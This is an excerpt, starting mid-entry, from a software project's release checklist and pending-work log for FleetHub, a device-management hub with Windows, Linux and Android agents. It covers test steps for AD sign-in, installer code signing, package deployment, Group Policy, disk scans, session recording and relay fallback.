telling the operator the hub was stripping the payload. The hub was not: it stores and sends
exactly the arguments it receives. Whether the model or the provider shortened the call cannot
be told from here, because the raw call is not kept. *Rejected:* keeping the raw model output
on every action row, which would put whole prompts-worth of text in the database to settle a
question the gate below makes mostly moot; and a retry cap per chat, which punishes a
legitimate second attempt as hard as a broken one.
- [ ] **A broken package card is answered to the model.** In an Ask-mode chat on the beta hub,
  ask the assistant to build any package, with a model that has been sending short calls if you
  have one. A `create_package` with no payload and no steps must come back in the chat as a
  refusal naming the fields it carried, and **no card** appears. A complete call still gives
  one card, and confirming it creates the package.
- [ ] **A repeat of an open card is refused.** With a card waiting, ask the assistant to make
  the same package again: it must point at the open card instead of adding a second. Decline the
  card, ask again, and a new one appears.

**Hub 1.181.0 -- Active Directory sign-in, and the first provider on a new Docker volume** (#4)
Hub only, no agent. Needs a domain controller that serves LDAPS (port 636) and a read-only
service account. Asked for by an operator setting up a Docker demo hub against plain on-prem
AD, with no ADFS or Entra. None of this has met a real DC: the ldap3 adapter in
`ldapauth.ldap3_connector` is the untested part, as the sync's was (see #4).
- [ ] **First provider on a new volume.** On a fresh Docker volume, follow
  docs/installation.md *The first sign-in provider* with the PowerShell command. The hub
  starts, and its log shows `[auth] Sign-in providers: Active Directory (ldaps://...)`.
- [ ] **A member signs in.** With `LDAP_LOGIN_GROUP_DN` set to a test group and a permission
  group mapping the same DN, a member signs in as `jdoe`, as `CORP\jdoe` and as their UPN.
  The Permission Groups editor lists the group DNs the sign-in carried.
- [ ] **Nested membership counts.** A user in a group that is itself a member of the login
  group signs in.
- [ ] **Everyone else gets the same sentence.** A wrong password, a user outside the group and
  a disabled user all show the same message; the hub log names the real reason for each.
- [ ] **No lockout from the hub.** With the domain's lockout threshold at 5, type one wrong
  password for a test account at a workstation, then five through the hub. The hub sends only
  three (the log says *AD's own count leaves 1 attempt(s)*), every refusal shows the same
  page, and `badPwdCount` on the account stops at 4. This is the first real read of
  `lockoutThreshold` and `badPwdCount`: check the log shows no *could not read the domain
  lockout policy* line.
- [ ] **A hand-written ldap:// is switched off.** Put `LDAP_SERVER=ldap://...` in the volume's
  .env without `LDAP_ALLOW_INSECURE`: the hub logs *configured but switched OFF* at start and
  the form does not appear.
- [ ] **A password with a space and #.** Save a service-account password like `Winter 2026 #1`
  at Settings -> Sign-in, restart the hub, and sign in: the bind still works.
- [ ] **TLS.** With the DC's certificate from an internal CA, sign-in fails until
  `LDAP_CA_FILE` points at the CA's PEM under `/state`, then works. `ldap://` is refused on
  save at Settings -> Sign-in.
- [ ] **Settings -> Sign-in.** The Active Directory fields save, the password shows as saved
  and never reads back, and clearing every provider is refused.

**No hub version -- Authenticode on every Windows file, Ed25519 on install.sh** (stage 1 of 2)

Until now only the *manifests* were signed. The agent exe, the client's exe and DLLs and the two
`.ps1` installers had no Authenticode signature. Explorer showed no publisher, SmartScreen
warned, and Defender was more suspicious of an unsigned LocalSystem service. Worse, `install.ps1`
and the hub's `onboard.ps1` download `agent-install.ps1` from `main` and run it unchecked, and
`onboard.sh` does the same with `install.sh`. **Stage 1 (this change) signs; stage 2 makes
those downloaders check, and must wait until stage 1's signed scripts are on `main`.** The
downloaders read `main`, so a check that shipped first would refuse every install. "No hub
version" holds for stage 1 only: stage 2 changes the hub's onboarding templates, so it carries
a `HUB_VERSION` bump and its release notes, and gets its own entry here.

- One signer, `tools/codesign.ps1`, using **Azure Trusted Signing** (account in East US,
  endpoint `https://eus.codesigning.azure.net/`). It fails closed on missing setup and re-reads
  every file with `Get-AuthenticodeSignature` afterwards. `agent/release.ps1` and
  `release_client.py` sign **before** hashing, so the Ed25519 manifest covers the signed bytes.
  Each script has a loud `-NoCodeSign` / `--no-codesign` escape hatch.
- `install.ps1` and `agent-install.ps1` are signed in place and pinned `-text`. `install.sh`
  gets a detached Ed25519 `install.sh.sig` from `tools/sign_script.py`, using the fleet key,
  in the same format as the manifests. `tests/test_script_signatures.py` fails on a missing
  or stale signature. **Edit an installer, then re-sign it, in the same commit.**
- *Rejected:* SelfUpdater also requiring Authenticode, because a `-NoCodeSign` release would
  then brick updates. Ed25519 stays the trust root and Authenticode is on top. Pinning the
  certificate thumbprint: Trusted Signing issues a new certificate every few days, so stage 2
  pins the publisher subject instead. `-ExecutionPolicy AllSigned` in `onboard.ps1`: it asks
  "run software from this untrusted publisher?" interactively on first use. Signing the
  hub-rendered onboarding scripts: they are rendered per code, so there are no fixed bytes to
  sign. The `irm | iex` bootstrap of `install.ps1`: nothing can verify the first script you
  fetch, so it is documented rather than "fixed".

- [ ] **Signing is set up on the release PC.** `powershell -File tools\codesign.ps1 -Check`
  prints *Code signing ready*.
- [ ] **The installers are signed.** `tools\codesign.ps1 -Path install.ps1,agent\install\agent-install.ps1`
  (one argument: commas, no spaces) and `python tools/sign_script.py
  agent-linux/install/install.sh` were run, and `python tests/test_script_signatures.py` passes
  on Windows. Then **write the publisher it prints into this entry**, because stage 2 pins it.
- [ ] **The next agent beta is signed.** After `.\release.ps1 -Version x.y.z -Channel beta`,
  the downloaded exe's Properties → Digital Signatures shows the publisher with a timestamp,
  and a beta PC still self-updates to it (proof that the manifest hashed the signed bytes).
- [ ] **The next client release is signed.** `FleetHubClient.exe` in the zip shows the
  publisher, and the Visual C++ runtime DLLs still show Microsoft.
- [ ] **SmartScreen.** Download the signed `install.ps1` and the agent exe on a clean PC
  through a browser, and note whether SmartScreen still warns. A brand-new publisher can
  need some reputation before the warning stops.

**Hub 1.182.0 (+ next Windows agent) -- reports on a Docker hub, sign-in over the relay, old
audit lines** (#215, #170, #199)
Three issue fixes in one release. **#215:** `deploy/docker/example.env` listed
`AGENT_REPORT_SECRET` as required, no agent has ever sent it, and the hub refused every report
while it was set -- a fresh Docker hub showed enrolled machines with no data. The hub now
ignores it and warns at startup; the agent logs a refused report as a warning with the hub's
reason instead of "Sent". Rejected: keeping it enforced with only a warning (every hub that set
it is already broken, so the warning would describe the outage, not prevent it). **#170:** a
replacement remote helper (the Windows session changed under it -- a sign-in) reads only
signals after its own offer, so on a session already relayed through the hub it never saw the
`relay` signal and the viewer sat on a black "Live (via hub)". The viewer now re-sends `relay`
when a new offer arrives while relaying (hub-only, works with installed agents). The agent half:
a session pinned to the console's logon screen now follows the sign-in (`follow_sign_in`);
pinned user sessions and RDP logon screens stay pinned. Rejected: the hub sending `auto` for a
logon-screen pick (Auto prefers an active RDP session over the console logon screen).
**#199:** audit lines from before 1.176.0 kept the TURN username/credential; they are scrubbed
once at startup (`fleet.scrub_audit_ice_credentials`, no hash chain to break) and redacted on
every read, and `sharing_web.peer_command_status` no longer hands them to a borrowing hub.
- [ ] **A Docker hub with the old line still reports.** On a hub whose `.env` still has
  `AGENT_REPORT_SECRET=...`, the startup log shows the *IGNORED* warning and an enrolled PC's
  temperature, serial and uptime appear within a minute.
- [ ] **Sign-in over the relay** (needs a PC reached through the hub relay -- this hub's normal
  state, *Owed locally* 16). Start a session with **Auto** on a PC at the logon screen, sign
  in: the pill stays *Live (via hub)* and the signed-in desktop appears within ~15 s, without
  pressing Start again. `remote-helper.log` shows the new helper *moving the session off WebRTC*.
- [ ] **Logon-screen pin follows the sign-in** (needs the next Windows agent beta). Pick
  *Session N -- logon screen* explicitly, sign in: the view follows into the new session. Then
  pin a signed-in user's session and switch user at the console: the view stays on the pinned
  session.
- [ ] **Old audit lines are clean.** On a hub that ran Remote sessions before 1.176.0, the
  *issue_command* lines for `start_remote_session` in the Audit Log show relay URLs with no
  `username` or `credential`, and a Remote session still connects.

**Hub 1.183.0 + agent 3.53.0 (beta) -- live deployment steps, Abort, Redeploy, Retry now** (#5, #217)
The deployment view shows what each machine is doing and which step it is on, PDQ-style, with
each step's result, exit code and own log, plus Abort, Redeploy selected and Retry now. The
step list comes from the agent's structured events, not from reading the log -- see *Live step
progress* under #5. Deploy the hub first; then cut agent 3.53.0 with `-Channel beta`.
- [ ] **Stages on any agent.** Deploy a package to a beta PC and to an offline PC. The offline
  one reads *Sent, waiting for the machine*; the online one goes *Running* and ends
  *Succeeded* within a second or two of finishing, not on the next half-minute pass.
- [ ] **Steps on agent 3.53.0.** Deploy a multi-step package (a driver pack) to a beta PC on
  3.53.0: the row reads *Step n of m · ...* while it runs, expanding it shows every download,
  step and the detection check going green in order, and *Log* under the running step follows
  its output live.
- [ ] **A failed step says why.** Deploy a package whose second step exits non-zero: the row
  reads *Failed at Step 2 · ...*, the step shows the exit code, and step 3 and detection read
  *Not run*.
- [ ] **Abort stops a running install.** Deploy a package with a long step (a PowerShell
  `Start-Sleep 300`), select the PC, **Abort**: the row reads *Aborting...* and then
  *Cancelled* within about ten seconds, the step reads *Aborted*, Task Manager shows no
  `powershell.exe` left from it, and the target is not retried.
- [ ] **An older agent is not pretended to.** On a PC still on 3.52.0, the step list shows the
  plan with the update hint, and **Abort** on it while it runs answers that it cannot be
  stopped, and the row keeps running to its real result.
- [ ] **Redeploy and Retry now.** **Redeploy** a succeeded PC: it runs again in the same
  deployment. After a failed attempt (*Waiting to retry*), **Retry now** sends it at once.
  A scoped operator's *Retry failures* only requeues machines in their scope.

**Hub 1.184.0 + Linux agent 0.4.1 (beta) -- Linux follows its release channel** (#21, #22)
Found 2026-11-24: a Linux box set to beta sat on 0.3.0 with 0.4.0 in the beta manifest. The Linux
agent never read the heartbeat's `update_channel`; it read the stable manifest only, and logged a
failed check at Debug. 0.4.1 compiles in both manifests and picks by the hub's channel name (the
Windows design), warns once per distinct update failure, gives the download its own 15-minute
timeout, and retries a given-up target after 24 h instead of never. The hub only rewords the
Linux install hint, which named one NAS product. Cut 0.4.1 with `-Channel beta`.
**Rejected:** a hub-sent "update now" command. It would not reach 0.3.0 any more than the
channel does, and it would give the hub a say in when code runs that the channel design keeps
out of its hands.
- [ ] **Bootstrap a 0.3.0 beta box.** Add the beta `FLEETHUB_UPDATE_MANIFEST_URL` line from the
  0.4.1 notes to `/etc/fleethub/agent.env`, restart, and check the box reaches the newest beta
  within about 15 minutes. Then remove the line and restart.
- [ ] **The channel is followed.** On 0.4.1, `journalctl -u fleethub-agent | grep channel`
  shows *Release channel is now beta*. Moving the box to stable in the console logs the change
  back on the next heartbeat, and the box does not downgrade.
- [ ] **A failure is visible.** Temporarily point the override at a missing manifest: the
  journal shows one `[update] check failed: ... 404` warning, not one every 15 minutes.
- [ ] **The install hint is generic.** The Linux tab of the onboarding wizard says *NAS and
  appliance systems*, in English, German and Spanish.

**Linux agent 0.5.0 (beta) -- End task, Restart, patch install, installed software** (#14, #22, #25)
Agent only: the console and the patch scheduler read the capability report, so nothing on the
hub changes. Cut with `agent-linux/release.ps1 -Version 0.5.0 -Channel beta`, which writes
the beta manifest on `main`. It follows `linux-agent-v0.4.1-beta`, cut on 2026-11-24, so a box
on 0.4.1 and the beta channel takes it within about fifteen minutes.
**Rejected:** relaunching a non-service process on Restart, as Windows does. argv, environment,
cwd, terminal and the user's session cannot be read back faithfully from /proc, so the
relaunch would be a different program sharing a path. Also rejected: `apt-get upgrade` of
everything in a run (a run installs what was approved), and filtering the software list to
`apt-mark showmanual` (it hides the libraries a vulnerability question is about).
- [ ] **End task.** On a 0.5.0 box, open Processes, right-click a `sleep 600` started from the
  Terminal tab, **End task**: it is gone within a second. Then a process that ignores SIGTERM
  (`bash -c 'trap "" TERM; sleep 600'`): the result says it was force-killed after 5 s.
- [ ] **Refusals.** End task on `systemd` (pid 1) and on `fleethub-agent` both fail with the
  reason, and the box stays up.
- [ ] **Restart.** Restart on an nginx or cron process restarts the unit (`systemctl status`
  shows a fresh start time). On a desktop app it refuses with *not part of a system service*;
  on a process started from the Terminal tab it refuses because it runs inside the agent's own
  service, and the agent keeps running.
- [ ] **Patch run.** Approve one apt update for a Debian/Ubuntu box, run it with *If required*:
  the target reads Applied within a minute of the command finishing, without a restart unless
  it was a kernel. Repeat with a kernel update and check the box restarts after five minutes.
- [ ] **Software.** The box's Software section lists its packages with versions, and the
  report sheet's Software CSV includes it.
**Hub 1.185.0 -- a CA certificate for Active Directory sync** (#4)
Sync trusted only the image's public CA list, so a DC with an AD CS certificate failed every
pass with `CERTIFICATE_VERIFY_FAILED`, and the CA field on the sign-in page did not apply to
sync. `directory.ca_file` names a PEM file on the hub, the same shape as `LDAP_CA_FILE`.
Rejected: telling operators to set `SSL_CERT_FILE` to a hand-built bundle -- it works (it was
the interim fix on the first real domain) but changes trust for every TLS call the hub makes
and goes stale with the image.
- [ ] **Sync trusts the enterprise CA.** On a hub whose DC has an AD CS certificate, set
  *CA certificate* under Settings -> Active Directory to the root CA's PEM file, press
  **Sync now**: the status card reads OK and counts the OUs. Empty the field again: the same
  `CERTIFICATE_VERIFY_FAILED` comes back, so the setting is what fixed it.
- [ ] **A wrong path says so.** Set it to a file that does not exist: the card names
  `directory.ca_file` and says to put the file under /state, rather than a bare error.

**Hub 1.187.0 + agent 3.54.0 (beta) -- If / Else and Stop steps, download conditions** (#5)
A package can branch on what the machine is (model, Lenovo model name, manufacturer, SKU,
chassis, memory, Windows version / build / release, architecture, BIOS, domain, AD, custom
fields), what is on it (file, registry value, installed program), a PowerShell check, or the
previous step's exit code -- and a payload can be downloaded only where a condition holds. See
*Package conditions* under #5. Check it on the test hub pinned to 1.187.0 first; then cut agent
3.54.0 with `-Channel beta` and run the boxes below on the beta PCs.
- [ ] **The right branch on real hardware.** Build *Drivers by model*: If manufacturer starts
  with Dell → If model contains your Dell model → unpack + pnputil, Else If manufacturer is
  LENOVO and model name contains your ThinkPad's name → its pack, Else → Stop (failure,
  "Unsupported model"). Deploy to one PC of each and one other: each takes its branch, the
  other lanes read *Not run* (struck through), and the third ends *Failed* with the message.
- [ ] **Only the matching pack downloads.** Give each pack *Only download on some machines*
  with its manufacturer: on the Dell the Lenovo download reads *Not run · not needed on this
  machine*, and no Lenovo zip appears under `%ProgramData%\...\packages` while it runs.
- [ ] **Lenovo's model name.** On a ThinkPad, *Test on a machine* says the hub cannot tell
  (it has no model name), and the deploy itself matches `hw.model_name` contains "ThinkPad".
- [ ] **Step n of m counts only what runs.** While the pnputil after a skipped branch runs, the
  row reads *Step 3 of 3*, not a number past the total.
- [ ] **An older agent is refused, not sent.** Deploy the same package to a PC still on 3.53.0:
  it fails at once with "needs agent 3.54.0 or newer -- this machine runs 3.53.0", and after
  the agent updates, *Retry failures* sends it.
- [ ] **A Stop that succeeds skips detection.** An If whose Then is Stop (success) on a machine
  that matches: the deploy reads *Succeeded* and detection reads *Not run*.
- [ ] **German and Spanish.** The If card, the condition builder and the preview read in the
  chosen language with no `packages.cond...` keys showing.

## 📋 Owed locally — what a cloud session could not do   ·   updated 2026-10-23

**Read this first when working on the machine that holds the signing key.** Everything below
was built, tested and pushed from a Linux container with no Windows, no Android device and no
Ed25519 fleet key, so each item here is blocked on exactly one of those three. A session that
opens this repo locally should surface this list before anything else, then tick items off
here as they happen. The per-feature detail lives in each entry; this is the index.

**0. Deploy order.** ~~Hub **1.134.0** first, then the Windows agent.~~ **Done in that order on
2026-10-02:** 1.134.0 merged in PR #95 (`6fd03a7`), agent 3.39.0 cut after it (`d3a221c`).

**1. ~~Windows agent release 3.39.0~~ -- released 2026-10-02**, tag `agent-v3.39.0` on `6fd03a7`,
manifest committed in `d3a221c`. What remains is item 4's first contact. History kept below
because the 3.38.0 notes once claimed a fix it did not carry. 3.38.0 was cut on 2026-09-30 (`f769f6e`, tag on `77dc40b`) with the software inventory (#25 B)
and the `bash`/`sh` refusal. **It did NOT carry the BitLocker heartbeat fix** (`0b3d62a`, "Stop
a pending BitLocker report from knocking a PC offline"): that commit was written on a parallel
branch two minutes before the cut and merged afterwards in PR #92, together with a section in
`3.38.0.md` describing it as shipped. The archive copy of `3.38.0.md` has been put back to what
was released, and the fix is announced in 3.39.0's notes instead. 3.39.0 carries:
- `PostureInventoryReporter` -- the Security posture card, the sheet's posture table and the
  Reports fleet table (#25 D). No `MIN_*` constant: no posture row means "waiting".
- The BitLocker fix above (`FleetClient` and `BitLockerInventoryReporter`).
- Nothing else: `git diff f769f6e..HEAD -- agent/src` shows exactly those two.
- **Before cutting it:** `dotnet test agent/TempMonitorAgent.slnx` -- the whole suite (537)
  passed on Windows on 2026-10-02, including `PostureInventoryTests`, `SoftwareInventoryTests`,
  `RunScriptShellTests` and `EventLogTests`. Then `git status` for rewritten
  `tests/fixtures/*.fhb` before staging.

**2. Linux agent.** 0.3.0 was cut on 2026-09-30 (`2afb06d`) with its signed manifest committed,
so Linux self-update exists and a fresh `install.sh` from `main` verifies against a real
manifest. **Still owed:** 0.3.0 has to be installed by hand once on every Linux box that was on
0.2.x -- that tree has no `Update/SelfUpdater.cs`, so those machines cannot fetch it themselves
(re-running `install.sh` keeps the secret, the enrollment identity and the hub override; the
operator wording is in `agent-linux/release-notes/0.3.0.md`). **Fixed 2026-10-02:** `install.sh`
hashed the downloaded binary by file name, and GNU `sha256sum` prefixes its output with `\` when
the name contains a backslash, so a genuine binary under such a path was refused as tampered. It
now hashes from stdin. `tests/test_linux_installer.py` had hidden this on Windows by running the
WSL launcher instead of Git's bash, which also made its refusal checks pass vacuously; the test
now resolves bash through PATH and refuses to run without a working one. ~~**Still owed on
Windows:** the first install is not checked against `agent.manifest.json`.~~ **Done 2026-10-02**
(CWE-494, the Windows half of PR #91): with neither `-AgentExe` nor `-AgentUrl`,
`agent-install.ps1` verifies the signed stable manifest against the fleet key and the download
against the signed sha256, and `install.ps1` no longer asks the GitHub releases API for "the
newest agent-v*" (which could also have handed back a beta). The binary is now fetched *before*
the running service is stopped. Windows PowerShell 5.1 has no Ed25519, so the verifier is RFC
8032 over `BigInteger`, compiled with `Add-Type`; `tests/test_windows_installer.py` checks it
on 5.1 and 7 against the production signature and against `cryptography` on random keys,
including the refusals. *Rejected:* bundling BouncyCastle.dll beside the script (a second
download from the same place, verifying the first), Authenticode (the agent is not
Authenticode-signed and the trust root is the offline key, not a CA), and a key parameter.
**Owed:** one real install from the web on a clean PC -- only a local server has been used,
never the GitHub release redirect. Still to decide: the unmerged
`fix/linux-agent-web-installer` branch -- its hand-made manifest commit must not be merged
over the real one.

**3. Android.** The whole of *Hardware validation still owed (roadmap #23)* near the end of
this file, on the reset Galaxy A15 once USB debugging is re-authorised. Unchanged by this batch.

**4. First contact on real machines, once 1 and 2 have propagated:**
- **#25 software:** open a PC's Report tab and compare the Software list with Settings → Apps
  on the same PC; sign in a second user and confirm their per-user installs appear; time the
  walk on the machine with the most MSI patches.
- **#25 printing:** print one sheet from Chrome and one from Edge (only ever checked on screen).
- **#25 D posture, as LocalSystem:** `PostureReader` has only ever run unelevated, on one domain
  PC (see the #25 D entry). Confirm the TPM row reads (it was "Access denied" unelevated), that
  the firewall rows match `Get-NetFirewallProfile -PolicyStore ActiveStore`, and how long the
  read takes on a DC-adjacent PC with a large Administrators group (5.3 s on the first one).
- **#19 shadow AI:** a PC with ChatGPT or Claude desktop installed shows up under Reports →
  Generative AI apps.
- **#22 processes:** open the Processes card on a Linux box with systemd; the list should
  appear within about five seconds and the Services column should name units.
- **#26 assistant, against a real provider:** only ever driven by a scripted stand-in. Point
  Settings → AI at the provider in use and confirm it accepts the `tools` list (a model without
  tool calls answers with a sentence saying so), that a "restart PC-x" request produces a card
  and no command until Confirm, and that the pinned panel lays out on a phone and at 900-1100px.
- **#26 package building (hub 1.136.0):** switch on *Let the assistant use the internet* and ask
  for "a package that installs VS Code" and one for software not in winget. Check the package's
  switches against the vendor's documentation, then deploy each to one test PC and confirm
  the detection rule turns it green. Also confirm the hub's own network lets it reach
  api.github.com and vendor CDNs directly, without a proxy.
- **#16 events, #18 sweep, #19 BitLocker:** the checks already written in their entries -- all
  three shipped in agent 3.37.0 and none has been confirmed on a real machine.

**4c. Group Policy (#32), hub 1.159.0 (on `main` since 2026-10-22) then agent 3.48.0 on beta -- agent not released.** The agent half
(`agent/src/TempMonitorAgent/GroupPolicy/`) compiles and its 24 tests pass, but it has only ever
run against a dictionary standing in for HKLM. Owed, in this order: ~~deploy the beta hub from the
`beta` branch~~ (done, 1.165.0); cut the agent as a beta with
`.\release.ps1 -Version 3.48.0 -Channel beta -NotesFile .\release-notes\3.48.0.md` (a MINOR --
the hub reads `gpo_version` presence, so no hub constant changes; only PCs pinned to beta take
it); then on one beta PC, elevated:
- link a policy with `SOFTWARE\Policies\Microsoft\Edge\HideFirstRunExperience = 1` (DWORD) to
  its OU; within about two minutes `reg query` shows it, the marker
  `HKLM\SOFTWARE\FleetHub\GroupPolicy` lists it, and the resultant set says Applied;
- set a value by hand first on a second PC and confirm it stays and reads Managed elsewhere;
- unlink the policy and confirm the value and the marker are removed;
- on a domain-joined PC, link a value a real domain GPO also sets and confirm the agent does not
  fight `gpupdate /force`;
- uninstall from the hub and confirm the values are gone afterwards.
Scripts and agent settings need no agent release; check one run-once script on an online PC.

**4d. The Group Policy editor's agent half (#32 editor, phases 1-3) ships as ONE release,
Windows agent 3.49.0 -- not released.** The owner chose on 2026-10-30 to release the three
phases' agent halves together rather than as 3.49.0, 3.50.0 and 3.51.0; the per-phase numbers
that appeared in earlier drafts are gone. 3.49.0 also carries the version pins (item 17) and the
VM telemetry fix (item 18), and its notes (`agent/release-notes/3.49.0.md`) cover all of it. What
has been checked: `PolicyDefinitionsReader`'s hash is pinned to the hub's by a test vector, and
the hub's parser ran on this machine's real template set (3,557 settings, 1.8 MB zipped, parsed
in 0.6 s); `RegistryPolFile` round-trips this machine's real gpedit-written `Machine\Registry.pol`
and `User\Registry.pol` byte for byte; `GptIni` leaves its real `gpt.ini`'s extension lines as
gpedit wrote them; the uninstall script's `Registry.pol` editor ran on copies under PowerShell 5.1
and 7. What has not: anything over HTTP or `RefreshPolicyEx` on a real PC. Owed: once the beta
hub runs 1.174.0, cut `.\release.ps1 -Version 3.49.0 -Channel beta -NotesFile
.\release-notes\3.49.0.md` (set the date in the notes' heading to the day it is cut), then the
boxes under *Hub 1.172.0*, *Hub 1.173.0* and *Hub 1.174.0* above. A fix-up to it is the next
MINOR, 3.50.0 -- never 3.49.1 (owner, 2026-10-30).

**4b. Disk usage (#27), hub 1.138.0 then agent 3.40.0 -- released 2026-10-05**, tag
`agent-v3.40.0` on `541c120`, manifest in `5767724`. What remains is the first-contact list
below. The fill forecast and the History chart fill from the volume sensors with no agent
change. The pre-release checklist is kept as history:
- ~~Run `dotnet test agent/TempMonitorAgent.slnx` **from an elevated prompt** once.~~ **Done
  2026-10-05** on the owner's PC: 10.1 s for C:, 128,363 folders and 393,823 files, 210 MB
  peak working set, 7.0 MB full-tree upload. That run found that on-disk sizes ignored CompactOS
  (WOF) compression, which keeps a compressed file's bytes in the WofCompressedData stream. As
  a result the scan accounted for only 83.9 of 99.9 GB used. Fixed (on disk now counts every
  stream, see `ACompactOsFileCountsItsWofStreamOnDisk`). **Run it elevated once more** after
  that fix: "Accounted on disk" should now be within a couple of GB of "used". The remainder
  is NTFS metadata streams and shadow copies.
  `DiskUsageTests.ReadsTheSystemDriveWhenElevated` is still the only test that reads a real MFT,
  and it prints `SKIPPED` when not elevated.
- Check `git status` for rewritten `tests/fixtures/*.fhb`.

First contact on one PC:
- Press *Scan now*, then check `companion.log` for the scan time, the folder and file counts,
  the number of history lines, and the peak working set on the biggest disk.
- Check the size of the first full upload (`diskusage\<C>.upload.gz` before it is sent) and how
  long the hub's worker takes to apply it (`logs/disk_history/`).
- Expect the first rollout to queue one full tree per PC on the hub, applied one after another.
- Compare three folder sizes with WizTree (or Explorer's Properties) on the same PC.
- Confirm `%ProgramData%\FleetHub\Agent\diskusage` is not readable by a standard user.
- After the second day's scan, check that *What changed* names the folder that actually grew.

**4c. Firmware flashes that never applied (#9), hub 1.139.0 then agent 3.41.0 -- released
2026-10-06**, tag `agent-v3.41.0` on `7e92872`, manifest in `77563a5`. What remains is the
first contact, once the agent has propagated. On FCOM1109, which has BitLocker on with
TPM + PIN:
- Edit the OptiPlex 7020 1.28.1 image's switches if needed, flash it, and restart the PC.
- The target row should show the update tool's exit code, `BitLocker: suspended`, and the Dell
  log. After the restart it should be **applied**. If not, the log is now the evidence.
- Delete the 0 KB `OptiPlex_7020_1.28.1_SEMB.exe` image once its stuck update has failed on
  its own. That happens on the first scheduler pass after the hub deploys, because the
  machine has already restarted.

**4d. Hub relay fallback (#2) and the #17 residue columns, hub 1.141.0 then agent 3.42.0.**
Built 2026-10-08. Deploy the hub first; the relay is only offered by an agent that says so in
its offer, so nothing changes for a machine until 3.42.0 reaches it. Then cut the agent with
`agent/release.ps1 -Version 3.42.0` -- the whole suite (587) passed on Windows on 2026-10-08,
and the browser half was checked against real output of the agent's own H.264 encoder replayed
through `remote_relay.py` (decoded, 640x360, first frame 63 ms after load, input queued).
Never tried against a live session. First contact:
- With the relay healthy, open a session and confirm nothing changed: **Live**, not
  **Live (via hub)**, and no `remote_session_relay` row in the audit log.
- Stop coturn (`wsl -d FleetHubTurn -- sudo systemctl stop coturn`) and open a session to a
  machine off the hub's LAN. Within about twenty seconds the pill should read
  **Live (via hub)**, the audit log should have one `remote_session_relay` row, and
  `remote-helper.log` should say "Console asked for the hub relay". Move the mouse, type, and
  press Ctrl+Alt+Del; lock the screen (the picture should follow, the geometry line should
  update). Watch the hub's CPU and the stream's delay at the Balanced preset, and note both.
- Try the same through the public hostname (Cloudflare tunnel), not just the LAN address: a
  proxy that buffers responses is the one thing the long-poll design assumes away.
- Restart coturn afterwards.
- **#17:** after 3.42.0, add a subscription and check a machine's `event.id_<n>.count` stays
  absent for one heartbeat and then reads 0, and that `machine_event_state.collected_version`
  is filled.

**4e. MAC vendor snapshot (#18).** The lookup is built and tested; the table it reads,
`hub/data/oui.tsv.gz`, is generated by `python tools/refresh_oui.py`, which downloads the three
IEEE registries (about 5 MB together) from standards-oui.ieee.org. Not yet run -- it needs the
owner's go-ahead for the download. Until it is committed, sweeps show no vendor line, except the
"Private address" label, which needs no table.

**5. Decisions only the owner can take** (left alone on purpose, not forgotten):
- ~~**#19 remote session recording**~~ -- **decided by the owner 2026-10-08/09 and built**,
  hub 1.142.0 + agent 3.43.0; the agent release and a lock-screen check are owed, see 6 below.
- ~~**#18 Intune/Azure cross-reference**~~ -- **declined by the owner 2026-10-08**, see #18.
- ~~**#18 MAC vendor (OUI) lookup**~~ -- **owner chose a committed snapshot, 2026-10-08**; built,
  see 4e.
- ~~**#17's two residue columns**~~ -- **built 2026-10-08** with the agent half, as agreed;
  ships with agent 3.42.0 (see 4d).
- **#11** -- the Flutter client has still never talked to a live hub.

**6. Session recording (#19), owed on Windows.** Built and unit-tested 2026-10-09; the badge was
seen on a real desktop with `--recording-badge-test`. Still owed:
- **Cut agent 3.43.0** after hub 1.142.0 is deployed (hub first, as always). Until then every
  recording fails cleanly with "the PC did not confirm the recording badge".
- **The lock screen and the logon screen.** Run `TempMonitorAgent.exe --recording-badge-test 60`
  session-injected as SYSTEM (or record a real session), press Win+L, and confirm the badge
  is on the lock screen and stays above LogonUI; sign out and confirm it at the logon screen.
  A desktop it cannot reach ends the recording by design -- if that happens on every lock,
  the badge's access mask (`BadgeDesktopAccess`) is the first suspect.
- **A real recording end to end:** start, extend at the countdown, switch PCs on the Remote
  page, stop; play and download it from Recordings; share it with a group and check a member
  can watch and a non-member cannot.
- **First real attempt failed (reported 2026-10-09):** "Recording failed: the PC could not show
  the recording badge" on AIO-HOBBY, three times in a row. The helper reported `failed` with
  *could not attach to the input desktop (win32 170)*, which is `ERROR_BUSY` from
  `SetThreadDesktop`. The hub had discarded that reason; it was recovered from
  `remote_signals`. From hub 1.143.0 the reason is kept on the recording (`end_detail`), shown
  after the message and written to the `recording_end` audit entry. That makes the next
  failure diagnosable from the console instead of from the database.
- **Cause found and fixed in source, 2026-10-09; owed as agent 3.43.1.** The badge thread
  was started as an STA. The runtime initialises COM before the thread's first line, and the
  first STA in a process gets COM's hidden, message-only `OleMainThreadWndClass` window at
  that moment. A thread that owns a window cannot `SetThreadDesktop`, even to a new handle of
  the desktop it is already on. `EnumThreadWindows` does not list message-only windows, so
  the thread looked empty. The badge thread now starts as an MTA, attaches, and then switches
  to STA (`TrySetApartmentState(Unknown)` then `STA`). Setting STA after the attach without
  `Unknown` does not work, because on .NET 10 a thread with no apartment set is already MTA.
  The same change closes a badge that comes up after its timeout, which used to stay on
  screen for the rest of the session, and reports the desktop with a failure.
  `RecordingBadgeTests` pins all of this against a private desktop, with no SYSTEM rights
  needed. Each test failed on the old code, and the suite stays at 595/595. Still owed:
  - **Cut agent 3.43.1** (`agent/release.ps1 -Version 3.43.1`; a PATCH, nothing new to gate).
  - **Verify as SYSTEM:** record a real session on AIO-HOBBY, then press Win+L to check the
    follow to Winlogon. The tests prove the attach only as an ordinary user against a private
    desktop.

**7. Hub in Docker (#28), owed on the hub host.** Image, compose file and publishing workflow
built 2026-10-09 (hub 1.143.0). The image was built and run locally against a scratch volume:
healthy, image mode on, state kept across a recreate, `.env` writable. Still owed:
- **The first GHCR publish:** merge to `main` and confirm the workflow pushes `1.143.0` and
  `latest`. **Then make the package public** (owner decision, 2026-10-09): GitHub creates every
  new package private, and visibility can only be changed by hand. Go to the package's
  *Package settings* → *Danger Zone* → *Change visibility* → *Public*. This is one-way. Until
  then, `docker compose pull` fails on a host with no `docker login ghcr.io`.
- **The cutover** in README → *Running the hub in Docker*: stop the service, copy `.env`,
  `logs\` and `data\` into the volume, `up -d`, and repoint the tunnel. Then confirm through
  the **tunnel hostname** that agents heartbeat, long-poll and transfer files, and that the
  console's Live view works (the same non-buffering check as 4d).

**8. Onboarding codes and signed telemetry (#29), owed on Windows, a phone and the signing key.**
Built 2026-10-12 (hub 1.144.0). The hub suite, the Windows agent tests (599), the Linux agent
tests and Android Core (251) passed on Windows. The Android **app** project was not compiled:
